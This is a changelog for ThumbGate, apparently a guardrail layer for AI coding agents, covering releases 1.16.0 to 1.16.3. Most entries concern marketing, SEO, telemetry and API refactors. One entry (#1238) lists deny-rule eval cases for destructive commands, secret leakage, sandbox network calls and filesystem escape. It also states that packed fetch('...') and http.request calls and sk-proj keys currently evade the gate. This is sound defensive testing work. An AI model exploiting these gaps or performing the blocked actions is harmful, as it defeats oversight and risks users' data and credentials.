- [#1302](https://github.com/IgorGanapolsky/ThumbGate/pull/1302) [`18c22cd`](https://github.com/IgorGanapolsky/ThumbGate/commit/18c22cd7a7947553fffbc537c297fc02a1ed1819) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Emit marketplace copy pack markdown and JSON from the GTM revenue loop so launch surfaces stay aligned with current buyer signals.

- [#1298](https://github.com/IgorGanapolsky/ThumbGate/pull/1298) [`46636b0`](https://github.com/IgorGanapolsky/ThumbGate/commit/46636b01217ffacac70f9466672455b4b04835ef) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Filter corrupted GitHub repository descriptions out of the GTM revenue prospect queue so outreach drafts stay evidence-backed.

- [#1293](https://github.com/IgorGanapolsky/ThumbGate/pull/1293) [`325f274`](https://github.com/IgorGanapolsky/ThumbGate/commit/325f274de9625894e2be49939d76f00e2f7c72f6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a warm discovery revenue queue, preserve lead source metadata through sales imports, and align Reddit outreach copy with the workflow hardening sprint offer.

## 1.16.3

### Patch Changes

- [#1290](https://github.com/IgorGanapolsky/ThumbGate/pull/1290) [`f54046a`](https://github.com/IgorGanapolsky/ThumbGate/commit/f54046a236d03b60839d01b0147b9bd5e497baca) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add evidence-backed GTM handoff outputs so the revenue loop emits first-touch drafts, pain-confirmed follow-ups, proof-timing guidance, and JSONL prospect queues for operator outreach.

## 1.16.2

### Patch Changes

- [#1288](https://github.com/IgorGanapolsky/ThumbGate/pull/1288) [`7fb0caf`](https://github.com/IgorGanapolsky/ThumbGate/commit/7fb0caf4e362de6b44aa0bb0056e0a29dd79f4b8) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add tracked Aiventyx marketplace CTAs and operator-ready listing export assets.

- [#1284](https://github.com/IgorGanapolsky/ThumbGate/pull/1284) [`fdf1933`](https://github.com/IgorGanapolsky/ThumbGate/commit/fdf19337238408f99e01d10081cb9e0e60c1bd83) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Harden the GTM revenue loop with evidence-based target scoring, operator-ready CSV prospect queues, and a discovery-first launch checklist that prioritizes validated outreach over stale broadcast playbooks.

## 1.16.1

### Patch Changes

- [#1282](https://github.com/IgorGanapolsky/ThumbGate/pull/1282) [`ae0587c`](https://github.com/IgorGanapolsky/ThumbGate/commit/ae0587c0c1e0dcdd929e648ccfe81b4a4085937f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add an Aiventyx marketplace revenue lane with Free, Pro, and Teams listing payloads, a 90-day paid-conversion plan, and generator coverage for repeatable operator artifacts.

- [#1276](https://github.com/IgorGanapolsky/ThumbGate/pull/1276) [`6c66dab`](https://github.com/IgorGanapolsky/ThumbGate/commit/6c66dabc572a2ff2273c4dd3bbed256890b79f89) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add provider-native action normalization for Anthropic tool use, OpenAI tool calls, and MCP tools/resources/prompts payloads, including token/cost budget enforcement before workflow execution.

## 1.16.0

### Minor Changes

- [#1122](https://github.com/IgorGanapolsky/ThumbGate/pull/1122) [`de61abe`](https://github.com/IgorGanapolsky/ThumbGate/commit/de61abe37bb58d217aad7299f3b5cb8e411d1a09) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(feedback-stats): emit structured `actionableRemediations` alongside prose `recommendations`

  `analyzeFeedback()` / `feedback_stats` now returns a machine-actionable `actionableRemediations` array parallel to the existing prose `recommendations` list. Each entry has:

  ```ts
  {
    type: 'skill-improve' | 'pattern-reuse' | 'trend-declining' | 'trend-degrading' | 'high-risk-domain' | 'high-risk-tag' | 'delegation-reduce' | 'delegation-policy-review' | 'diagnose-failure-category',
    target: string,         // skill name, tag, domain, or failure category
    evidence: { ... },      // numeric signal (counts, rates) that triggered the rule
    action: string,         // canonical action verb consumers can switch on
    rationale: string,      // human-readable explanation of why this fired
  }
  ```

  This lets hooks and agents act on recommendations programmatically without regex-parsing prose strings. Prose output is unchanged and fully backwards-compatible; the new field is always present (empty array when no recommendations fire).

- [#1198](https://github.com/IgorGanapolsky/ThumbGate/pull/1198) [`17ec44b`](https://github.com/IgorGanapolsky/ThumbGate/commit/17ec44bbbce24b18c371c9a1789eabf283e51677) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(adapters): Cline adapter for Roo Code sunset capture

  Adds a first-class Cline adapter (`adapters/cline/.mcp.json`, `.clinerules`, `INSTALL.md`) and wires `npx thumbgate init --agent cline` to auto-register the ThumbGate MCP server in Cline's VS Code globalStorage settings and drop `.clinerules` into the project root. Updates README, landing page, and compare page to list Cline alongside Claude Code, Cursor, Codex, Gemini CLI, Amp, and OpenCode. Captures migration audience from Roo Code's announced 2026-05-15 shutdown.

- [#1161](https://github.com/IgorGanapolsky/ThumbGate/pull/1161) [`a46785c`](https://github.com/IgorGanapolsky/ThumbGate/commit/a46785cac7343210348c46b021f2457c148a2bdc) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Surface per-slug `/go/:slug` hits, checkout starts, and conversion rate on the
  dashboard telemetry feed. `getTelemetryAnalytics` now exposes a `trackedLinks`
  panel (`totalHits`, `totalCheckoutStarts`, `overallConversionRate`,
  `bySlug.<slug>.{hits,checkoutStarts,conversionRate}`, `topSlug`) so the
  `/v1/dashboard` API and `/dashboard` UI can show which tracked links actually
  drive checkouts. CLI telemetry is excluded from the rollup (web-only).

- [#1264](https://github.com/IgorGanapolsky/ThumbGate/pull/1264) [`d631ddd`](https://github.com/IgorGanapolsky/ThumbGate/commit/d631ddde9b93490a2c25164b56f1ca51731514b4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(api): push dashboard updates over Server-Sent Events on `/v1/events`

  Applies the "persistent channel beats per-turn HTTP round trip" pattern (the thesis of OpenAI's 2026-04 Responses-API WebSocket post) to the ThumbGate dashboard. Instead of re-fetching `/v1/feedback/stats` on a manual refresh, clients now subscribe once to `/v1/events` and receive pushed frames as feedback/rule-regen events happen.

  Surface:
  - **`GET /v1/events`** — Bearer-authed SSE stream. On connect the server emits an `event: connected` frame with the current server version; thereafter every `POST /v1/feedback/capture` emits an `event: feedback` frame (signal + tags + feedbackId + promoted) and every `POST /v1/feedback/rules` emits an `event: rules-updated` frame (path). Heartbeat comment frames every 25s keep Railway / proxy idle timers from closing the connection.
  - **Dashboard client** (`public/dashboard.html`) — subscribes immediately after `connect()` using `fetch()` + `ReadableStream` (needed instead of native `EventSource` so we can send `Authorization: Bearer …`). On any event the client re-pulls `/v1/feedback/stats` and re-renders the summary cards.

  Non-breaking: existing polled `/v1/feedback/stats`, `/v1/dashboard`, and `/v1/feedback/rules` endpoints are unchanged. Clients that don't open `/v1/events` behave exactly as before.

  Why: manual refresh was the only way to see new feedback land in the dashboard, which made live demo sessions awkward and hid the real-time nature of the feedback loop. SSE is the right tool for server→client pushes here — no WebSocket upgrade dance, no extra deps, survives Railway's proxy with `X-Accel-Buffering: no`.

- [#1269](https://github.com/IgorGanapolsky/ThumbGate/pull/1269) [`5ce97bf`](https://github.com/IgorGanapolsky/ThumbGate/commit/5ce97bf96509ddf736b824d56a7830330fe4b647) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(newsletter): send welcome email via Resend on subscription

  New subscribers to the ThumbGate newsletter now receive an immediate welcome email with the "one AI mistake prevented per email" framing and a CTA to thumbgate.ai/pro.

  The `/api/newsletter` endpoint fires the send in the background (Promise-then pattern) so the HTTP response stays fast and never fails on mailer errors. Missing RESEND_API_KEY degrades gracefully to a logged warning; the subscriber is still recorded.

### Patch Changes

- [#1140](https://github.com/IgorGanapolsky/ThumbGate/pull/1140) [`d675466`](https://github.com/IgorGanapolsky/ThumbGate/commit/d675466984975297f4ba8000289b3e2e961537e6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add Anthropic-aligned prompt caching and JSON response handling to the
  public ThumbGate shell, and persist prompt evaluation evidence in CI so
  regressions are easier to catch before release.

- [#1153](https://github.com/IgorGanapolsky/ThumbGate/pull/1153) [`b9d7f2c`](https://github.com/IgorGanapolsky/ThumbGate/commit/b9d7f2c5d39493f550b8a9926fd52d41d5038cd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(api): lazy-load commercial offer private boundary

  Move the commercial-offer helpers used by the hosted billing checkout
  path behind the private API module loader. The hosted runtime keeps the
  same behavior when the module exists, while partially extracted or
  public-shell deployments now fail with the standard
  `PRIVATE_CORE_REQUIRED` contract instead of assuming commercial offer
  logic is always bundled.

  This pins the current split at the checkout boundary:
  1. checkout attribution parsing now resolves plan/cycle/seat helpers
     through the private API module loader.
  2. checkout offer summaries now resolve pricing constants through the
     private API module loader.
  3. API regression coverage asserts that `/v1/billing/checkout` returns
     503 when the commercial-offer module is absent.

- [#1153](https://github.com/IgorGanapolsky/ThumbGate/pull/1153) [`b9d7f2c`](https://github.com/IgorGanapolsky/ThumbGate/commit/b9d7f2c5d39493f550b8a9926fd52d41d5038cd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(api): lazy-load lesson search and semantic private boundaries

  Move the remaining lesson-search and semantic-schema routes in the HTTP
  API server behind the private API module loader. The hosted runtime keeps
  the current behavior when those modules are present, while public-shell
  or partially extracted runtimes now fail with the standard
  `PRIVATE_CORE_REQUIRED` 503 instead of assuming the modules are always
  bundled.

  This pins two more hosted-only edges:
  1. `/v1/lessons/search` now resolves through the lesson-search private
     boundary.
  2. `/v1/semantic/describe` now resolves through the semantic-layer
     private boundary.
  3. API regression tests cover both the normal route behavior and the
     unavailable-module fallback contract.

- [#1153](https://github.com/IgorGanapolsky/ThumbGate/pull/1153) [`b9d7f2c`](https://github.com/IgorGanapolsky/ThumbGate/commit/b9d7f2c5d39493f550b8a9926fd52d41d5038cd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(api): lazy-load lesson synthesis private boundary

  Move lesson record read/write flows behind the private API loader so export, import, and lesson detail mutations fail with the standard private-core contract when the hosted lesson synthesis module is unavailable.

- [#1130](https://github.com/IgorGanapolsky/ThumbGate/pull/1130) [`5dcc446`](https://github.com/IgorGanapolsky/ThumbGate/commit/5dcc44656169dafef40538502103415adb00ca3c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - chore(brand): canonical TG monogram on README + Stripe coherence

  The canonical ThumbGate mark (TG gate monogram, dark rounded square with
  teal-to-cyan gradient frame) now renders consistently across the three
  public brand surfaces. Before this change each surface had drifted to
  its own raster:
  - Landing page (thumbgate.ai): already canonical (header + favicon + og.png)
  - Stripe product catalog: ThumbGate Pro and ThumbGate Team each had a
    different one-off upload (teal shield / dark gate-with-lightning).
    Re-pointed at `https://thumbgate.ai/assets/brand/thumbgate-icon-512.png`
    via the Stripe API so the checkout surface matches the landing page
    and the npm package page.
  - GitHub repo / npmjs.com: README had no brand image. Now renders the
    same canonical 128x128 PNG at the top so github.com visitors and npm
    installers see the same mark that renders on the landing page.

  `public/og.png` (already present, already canonical) still needs to be
  uploaded to GitHub's Settings -> Social preview separately — GitHub does
  not expose that surface via REST or GraphQL, so it can only be uploaded
  via the web UI.

- [#1196](https://github.com/IgorGanapolsky/ThumbGate/pull/1196) [`1ea88ec`](https://github.com/IgorGanapolsky/ThumbGate/commit/1ea88ec22d9a7904519a03063e5df54154ef6960) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(analytics): deepen buyer loss telemetry and expose loss-analysis reporting

  Capture first-party buyer behavior on the public landing pages so
  ThumbGate can explain lost dollars with evidence instead of anecdotes.
  - track section views, CTA impressions, page exits, and buyer email
    focus/abandon behavior on the homepage and Pro page
  - aggregate behavioral telemetry into funnel dropoff, inferred causes,
    explicit objections, and revenue-opportunity reporting
  - expose the synthesized loss-analysis view through
    `/v1/analytics/losses` and keep the OpenAPI surfaces aligned

  This release does not claim more revenue by itself. It makes the live
  buyer funnel diagnosable once deployed, which closes a major blind spot
  in why ThumbGate is not yet converting consistently.

- [#1226](https://github.com/IgorGanapolsky/ThumbGate/pull/1226) [`947f12b`](https://github.com/IgorGanapolsky/ThumbGate/commit/947f12b6d55339d768127d814eded7dacca4a230) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - chore(canonical): thumbgate.ai across public pages and seo-gsd

  Replaced stale `usethumbgate.com` references with the canonical `thumbgate.ai` domain in `public/learn.html`, `public/compare/mem0.html`, `public/compare/speclock.html`, `public/llm-context.md`, and `scripts/seo-gsd.js`. PR [#1202](https://github.com/IgorGanapolsky/ThumbGate/issues/1202) attempted this fix and was closed as duplicate of [#1201](https://github.com/IgorGanapolsky/ThumbGate/issues/1201), but [#1201](https://github.com/IgorGanapolsky/ThumbGate/issues/1201) only shipped Multica guide content — the URL replacements never landed. Every canonical link, `og:url`, schema.org `url`, and llm-context reference on these pages now points at the active domain.

- [#1188](https://github.com/IgorGanapolsky/ThumbGate/pull/1188) [`6a8b0fb`](https://github.com/IgorGanapolsky/ThumbGate/commit/6a8b0fba6cde3b4b2b6bc7273bc3b5c1a3cb7e43) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(seo): add /guides/chatgpt-ads-trust page and ChatGPT-ads FAQ

  New SEO/GEO guide page threading the "pre-action gates" thesis
  against the ChatGPT ads rollout (CPC bidding went live 2026-04-21
  per Digiday; ads test started 2026-02-09 per TechCrunch).

  Adds a JSON-LD `FAQPage` entry on the homepage answering _why does
  the ChatGPT ads rollout matter to ThumbGate?_, and links the new
  guide from the ChatGPT GPT section with a "Why ChatGPT ads need
  gates" CTA.

  Canonical URL pinned to `https://thumbgate.ai/guides/chatgpt-ads-trust`.
  Pre-existing guide files still use the legacy `usethumbgate.com`
  domain that 301-redirects to apex but drops the path — a separate
  PR sweeps those.

- [#1274](https://github.com/IgorGanapolsky/ThumbGate/pull/1274) [`8310236`](https://github.com/IgorGanapolsky/ThumbGate/commit/83102360d50563f8af2764fede9d8bd4828aea7e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(chatgpt): harden the published GPT feedback-capture repair packet

  The ChatGPT GPT setup guide now fails closed when `captureFeedback` is unauthenticated or unavailable: it must say "Not saved in ThumbGate yet" instead of implying a reusable lesson was saved. The GPT Store packet also pins the canonical ThumbGate avatar and records a live audit of the published GPT drift so the wrong icon, stale Action instructions, and Bearer-auth setup issue can be repaired from evidence.

- [#1237](https://github.com/IgorGanapolsky/ThumbGate/pull/1237) [`4a549e6`](https://github.com/IgorGanapolsky/ThumbGate/commit/4a549e6e965c487f5ecd74a5af7afaeb6465b40a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add feedback-derived prompt/workflow evaluation so real thumbs-up/down signals can become reusable eval suites, CLI proof reports, and buyer-ready evidence artifacts.

- [#1207](https://github.com/IgorGanapolsky/ThumbGate/pull/1207) [`a0517d1`](https://github.com/IgorGanapolsky/ThumbGate/commit/a0517d1774333f482a639874b4a6881a2824c45a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(decision-journal): pin clock in metrics test to remove day-boundary flake

  `computeDecisionMetrics` now accepts an optional `options.now` and threads it into `initializeDaySeries`, so the rolling 14-day window is driven by an injectable clock rather than a fresh `new Date()` at aggregation time. The metrics test pins both the synthetic event base and the aggregator clock to the same reference timestamp, removing the race where CI crossing UTC midnight between event inserts and aggregation dropped events out of the window and failed `metrics.days.some((day) => day.evaluations > 0)`.

- [#1144](https://github.com/IgorGanapolsky/ThumbGate/pull/1144) [`61c65bf`](https://github.com/IgorGanapolsky/ThumbGate/commit/61c65bf3538608c4d484fc26f1cd60f0cfa541bf) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Trim additional internal analytics, orchestration, and operational scripts out of the public ThumbGate npm package so the shipped surface stays closer to a thin client.

- [#1238](https://github.com/IgorGanapolsky/ThumbGate/pull/1238) [`6e98379`](https://github.com/IgorGanapolsky/ThumbGate/commit/6e9837986963d3033f76724b47953d5af0b85a22) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(eval): expand gate-eval seed set 19→67 cases + wire into CI as regression gate

  Applying Anthropic's measure-first prompt-eval methodology to ThumbGate's gate layer. The existing `config/evals/agent-safety-eval.json` only had 19 cases — enough to prove the harness worked, not enough to catch regex drift. This PR widens coverage and turns the eval into a merge-blocker so any constraint change that breaks a case gets caught before ship.

  **Seed expansion (19 → 67 cases):**
  - `no-force-push` — 9 cases (long/short flag, --force-with-lease, flag-after-branch, extra whitespace, uppercase + 3 negative near-misses for normal push/tags/upstream).
  - `no-reset-hard` — 7 cases (HEAD~N, origin/main, @{u}, extra whitespace + soft/mixed/plain resets pass).
  - `no-rm-rf-root` — 8 cases (/, ../, ~, . + node_modules, dist, .cache, single file pass).
  - `no-env-in-code` — 10 cases (AWS/GitHub/OpenAI/RSA/EC/generic PEM + normal code, short AKIA prefix, doc prose, public key pass).
  - `no-skip-hooks` — 6 cases (--no-verify on commit/amend/push, --no-gpg-sign + normal commit/rebase pass).
  - `no-drop-table` — 8 cases (TABLE/DATABASE/SCHEMA, lowercase + SELECT/CREATE/TRUNCATE/DROP COLUMN pass).
  - `no-sandbox-network` — 9 cases (curl/wget/fetch/net.connect/http + safe log/math pass + 1 documented regex gap).
  - `no-sandbox-fs-escape` — 8 cases (/etc, /var, /usr, /home, ../, process.env + safe in-memory/local-require pass).
  - Generic npm-lint pass case (multi-input tool+content).

  **2 real regex gaps surfaced by the expanded coverage (tracked as follow-ups, not fixed here — scope discipline):**
  1. `no-env-in-code` does not catch OpenAI's `sk-proj-<alnum>{20+}` format because the embedded dash breaks the `[a-zA-Z0-9]{20,}` run. Pinned as `openai-project-key-gap-passes` so future tightening flips the expectation visibly.
  2. `no-sandbox-network` requires whitespace after `http`/`fetch`, so packed calls like `http.request(opts)` and `fetch('...')` slip through. Pinned as `sandbox-http-dot-request-gap-passes` and `sandbox-fetch-no-space-gap-passes`.

  **CI regression gate:**
  - New npm script `gate-eval:ci` runs `scripts/gate-eval.js run` which exits non-zero on any case failure.
  - Added step in `.github/workflows/ci.yml` immediately after `npm test` — any constraint change in `config/specs/*.json` that flips a previously-passing case (e.g. widens a deny regex and starts catching a "safe" case) will block merge until the eval JSON is consciously updated in the same PR.

  Net effect: every PR now has to take explicit responsibility for changes to gate behavior. No more silent regex drift.

- [#1206](https://github.com/IgorGanapolsky/ThumbGate/pull/1206) [`02fc119`](https://github.com/IgorGanapolsky/ThumbGate/commit/02fc119df9ef7411709e2ef3432b783a5eee7a09) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - marketing(gcp-mcp): Google Cloud Next 2026 piggyback — Agentic Data Cloud guardrails

  Adds `/guides/gcp-mcp-guardrails` SEO landing, four platform posts (LinkedIn, Reddit r/ClaudeAI, Bluesky, Threads) under `docs/marketing/gcp-mcp/`, and a Google Data Agent Kit compatibility card on the landing page. Captures the 24-hour news-window audience from Google's April 22 Agentic Data Cloud announcement by positioning ThumbGate as the feedback-driven enforcement layer that IAM and VPC Service Controls cannot represent. No new adapter — the Data Agent Kit drops into Claude Code, Codex, Gemini CLI, and VS Code, all first-class-supported by ThumbGate.

- [#1190](https://github.com/IgorGanapolsky/ThumbGate/pull/1190) [`ce688de`](https://github.com/IgorGanapolsky/ThumbGate/commit/ce688de68da4c42108a1fa5682679e914863a7c0) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - chore(brand): add 1280x640 GitHub social preview asset

  Add `public/assets/brand/github-social-preview.png` at GitHub's
  1280x640 spec, rendered from the same `thumbgate-icon-512.png`
  that Stripe product thumbnails and the homepage og.png reference.
  One canonical visual identity across marketing, checkout, and the
  repo social preview.

  Upload is a manual follow-up: Settings → General → Social preview.
  GitHub's REST and GraphQL APIs do not expose an upload endpoint
  for this field.

- [#1271](https://github.com/IgorGanapolsky/ThumbGate/pull/1271) [`19f3b8e`](https://github.com/IgorGanapolsky/ThumbGate/commit/19f3b8e96071b2af54a0b244109b0b4bb7678946) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - docs(gpt-store): sharpen GPT listing copy for discovery

  The live GPT listing had 3 conversations — not a product problem, a discovery problem. Description was jargon-heavy ("proof-backed Reliability Gateway workflows") and conversation starters buried the pain behind branded terminology.

  New short/full descriptions lead with the named pain ("Stop your AI agent from repeating mistakes") and starters match what developers type mid-frustration. Also adds an ACTION REQUIRED banner reminding the operator that the live listing needs a publish bump in GPT Builder for updated copy to appear.

  Version-metadata test assertions updated to match the new copy (starter text + short description).

- [#1191](https://github.com/IgorGanapolsky/ThumbGate/pull/1191) [`9bda185`](https://github.com/IgorGanapolsky/ThumbGate/commit/9bda1853211b86b2066075ba96d98009ab1d2640) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(guides): canonicalize guide pages to thumbgate.ai

  Rewrite `og:url`, `<link rel="canonical">`, and JSON-LD
  `url` / `mainEntityOfPage` / `publisher.url` on the remaining 11 guide
  pages from `https://usethumbgate.com` to `https://thumbgate.ai`.

  The legacy `usethumbgate.com` host 301-redirects to `thumbgate.ai` but
  drops the path, so Google saw every `/guides/<slug>` canonicalize to
  the bare apex and collapsed the topical signal across all guides into
  a single URL. Matches the chatgpt-ads-trust.html fix shipped in [#1188](https://github.com/IgorGanapolsky/ThumbGate/issues/1188).

- Add high-ROI agent operating-system planners for workspace routines, data-table agents, code-mode MCP, hybrid supervisors, graph knowledge layers, audit traces, inference caching, verifier scoring, and synthetic-data provenance gates.

- [#1239](https://github.com/IgorGanapolsky/ThumbGate/pull/1239) [`1a24251`](https://github.com/IgorGanapolsky/ThumbGate/commit/1a242519a4fbe90e4241e2fe782b4c51414964a7) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(lesson-inference): XML-tagged Claude prompt + 5 multishot exemplars

  Applies Anthropic's prompt-engineering playbook (ref: [Prompt Engineering course](https://anthropic.skilljar.com/claude-with-the-anthropic-api/287745)) to the LLM lesson-extraction prompt in `scripts/lesson-inference.js`. This is PR 2 of the high-ROI eval sequence (PR 1 was gate-eval seed expansion).

  **Why this prompt specifically:**

  `inferStructuredLessonLLM` calls Claude with a strict-JSON output contract. It hits exactly the three failure modes that XML tags + multishot exemplars are designed to fix:
  1. Model occasionally wraps JSON in code fences despite instructions → tightened with explicit `<guidelines>` clause + `no code fences` prohibition.
  2. Plain-text `Signal: positive` / `Conversation:` headers compete with the conversation content itself for the model's attention → replaced with scoped `<signal>`, `<user_context>`, `<conversation_window>` tags.
  3. Schema description without exemplars means the model has to synthesize shape from an abstract spec → replaced with 5 concrete `<example>` blocks drawn from real ThumbGate incident classes.

  **What changed:**
  - `LLM_LESSON_SYSTEM_PROMPT` rebuilt with `<task>`, `<output_schema>`, `<guidelines>`, `<examples>` section tags. Schema enum values moved to explicit pipe-delimited unions (`<debugging|implementation|question|error-report|constraint>`).
  - New `LLM_LESSON_MULTISHOT_EXAMPLES` constant — 5 exemplars covering: Edit-before-Read, force-push-to-main, deploy-verification, mock-to-live-in-tests, regression-test-pinning. Each exemplar is a `{signal, conversationWindow, output}` triple; `output` is the exact JSON the model should emit.
  - New `renderMultishotExamplesForPrompt()` renders the exemplar set as `<example><signal>…</signal><conversation_window>…</conversation_window><output>{…}</output></example>` blocks, then inlines them into the system prompt.
  - New `buildLessonUserPrompt({signal, context, windowText})` wraps the user-side content in `<signal>`, `<user_context>` (optional), `<conversation_window>` tags. `inferStructuredLessonLLM` now calls this helper, so the caller's `windowText` never competes with header text for attention.
  - Signal normalization preserved: `positive`/`up` → `positive`; `negative`/`down` → `negative`.

  **New regression tests (`tests/lesson-prompt-shape.test.js`, 9 cases):**
  - Every XML section tag (`<task>`, `<output_schema>`, `<guidelines>`, `<examples>`) is balanced and correctly ordered.
  - Every schema enum value (`ALLOWED_TRIGGER_TYPES`, `ALLOWED_ACTION_TYPES`, `ALLOWED_SCOPES`) appears in the prompt — accidental removal surfaces instantly.
  - Multishot exemplar count pinned at 5; must cover both `positive` and `negative` signals.
  - Every exemplar `output` is schema-valid JSON (trigger.type, action.type, scope enum checks; confidence in [0,1]; non-empty string tags).
  - Rendered `<example>` block extracts cleanly via a naive regex parser and round-trips through JSON.parse back to the source exemplar object.
  - `buildLessonUserPrompt` emits expected XML structure, normalizes signals, omits `<user_context>` when not provided.
  - System prompt contains explicit "no code fences / no prose" prohibitions.

  **What this does NOT change:**
  - No behavior change in `createLesson`, `extractTrigger`, `extractAction`, `extractToolCalls`, or any of the deterministic lesson-building pipeline. Those stay regex-driven and tested by the existing 30-case `tests/lesson-inference.test.js` suite (still green).
  - No measurement of the actual Claude-response quality improvement. That requires a lesson-eval suite analogous to `config/evals/agent-safety-eval.json` plus live API calls — queued as follow-up (`feat/lesson-eval-suite`). Today's PR ships the prompt upgrade and the shape-regression guard; quality measurement is the next loop.

  **Follow-up (not in this PR):**
  - `feat/lesson-eval-suite` — curate 30+ (signal, conversation_window, expected_lesson) tuples from `.claude/memory/feedback/lessons-index.jsonl` and wire into `scripts/gate-eval.js` as a live A/B suite that compares the old prompt vs the new prompt on the same conversation windows.

- [#1185](https://github.com/IgorGanapolsky/ThumbGate/pull/1185) [`a3952e2`](https://github.com/IgorGanapolsky/ThumbGate/commit/a3952e21e020a1c54bbe70f38cfff5a203e97082) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Refresh the public marketing surface with orchestration-vs-enforcement positioning, plus new buyer workflow pages for platform teams and regulated workflows.

- [#1153](https://github.com/IgorGanapolsky/ThumbGate/pull/1153) [`b9d7f2c`](https://github.com/IgorGanapolsky/ThumbGate/commit/b9d7f2c5d39493f550b8a9926fd52d41d5038cd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(mcp): lazy-load lesson search private boundary

  Move the remaining direct lesson-search import in the MCP stdio adapter
  behind the private module loader. This keeps the hosted/private runtime
  behavior unchanged while letting the public shell return the standard
  `private_core` availability payload if lesson search is extracted out of
  the public package.

  This pins the boundary in two ways:
  1. `search_lessons` now resolves through the MCP private-module loader.
  2. MCP tests cover the unavailable-module path for lesson search along
     with the existing private-core tool matrix.

- [#1153](https://github.com/IgorGanapolsky/ThumbGate/pull/1153) [`b9d7f2c`](https://github.com/IgorGanapolsky/ThumbGate/commit/b9d7f2c5d39493f550b8a9926fd52d41d5038cd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(mcp): lazy-load semantic and lesson-inference private boundaries

  Move the remaining direct semantic-layer and lesson-inference imports in
  the MCP stdio adapter behind the existing private-module loader. The
  public adapter now returns the standard `private_core` availability
  payload when those modules are absent instead of hard-requiring them at
  module load time.

  This keeps the public shell compatible with the current runtime while
  making the next extraction cut safer:
  1. `get_business_metrics` and `describe_semantic_entity` now route
     through the semantic-layer private boundary.
  2. `context_stuff_lessons` now routes through the lesson-inference
     private boundary.
  3. MCP tests pin both the loaded and unavailable paths so the public
     shell can shed these modules without breaking the adapter contract.

- [#1201](https://github.com/IgorGanapolsky/ThumbGate/pull/1201) [`e04c2b5`](https://github.com/IgorGanapolsky/ThumbGate/commit/e04c2b5f61bbc5d33625fe38990f89b904324329) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - marketing(multica): positioning play for self-hosted agent orchestration

  Adds `/guides/multica-thumbgate-setup` SEO landing page and four platform posts (LinkedIn, Reddit r/ClaudeAI, Bluesky, Threads) under `docs/marketing/multica/`. Captures the self-hosted-agent-orchestration audience (Multica + Claude Code + autopilot users) by positioning ThumbGate as the enforcement layer their autopilot setup is missing. No new adapter — Multica runs first-class-supported terminal agents (Claude Code, OpenCode) that ThumbGate already integrates with.

- [#1270](https://github.com/IgorGanapolsky/ThumbGate/pull/1270) [`8770d0c`](https://github.com/IgorGanapolsky/ThumbGate/commit/8770d0c6378031390bac1986178b91f3108dcfb5) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(operational-dashboard): match operational-summary's loud-failure behavior and full operator-key chain

  `operational-dashboard.js` was inconsistent with `operational-summary.js` in two ways:
  1. It resolved only `THUMBGATE_API_KEY`, missing the `THUMBGATE_OPERATOR_KEY` env var and `~/.config/thumbgate/operator.json` file paths that the rest of the CLI uses. This caused `north-star` to silently fall back to local data when the operator key was configured correctly for `cfo`.

  2. On 401/403 it caught the error and returned empty local dashboard data, mirroring the same silent-$0 bug just fixed in `operational-summary.js`.

  Both are now aligned: hosted config uses the shared `loadOperatorConfig()` chain, and 401/403 throw `hosted_dashboard_unauthorized`. Non-auth failures still fall back but tag `source: 'local-unverified'` with `hostedStatus` so the CLI can flag unverified data.

- [#1162](https://github.com/IgorGanapolsky/ThumbGate/pull/1162) [`252b648`](https://github.com/IgorGanapolsky/ThumbGate/commit/252b64800c4fada60e1d99c6b3a151e9b790dade) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(brand): regenerate public/og.png to match Stripe product icon

  Social card previews (LinkedIn, Twitter, iMessage) were serving the
  old legacy og.png while Stripe product pages used the canonical
  `thumbgate-icon-512.png`. CEO flagged the mismatch after a LinkedIn
  link preview showed the old wordmark banner instead of the current
  brand mark.

  Regenerate `public/og.png` at the standard 1200×630 social-card
  aspect, centered on the brand dark `srgb(6,16,21)` background, using
  the exact same `thumbgate-icon-512.png` that Stripe product images
  point at. One canonical visual identity across the marketing surface
  and the checkout surface.

  No HTML changes — every page that referenced `/og.png` inherits the
  new card automatically as social-platform caches refresh.

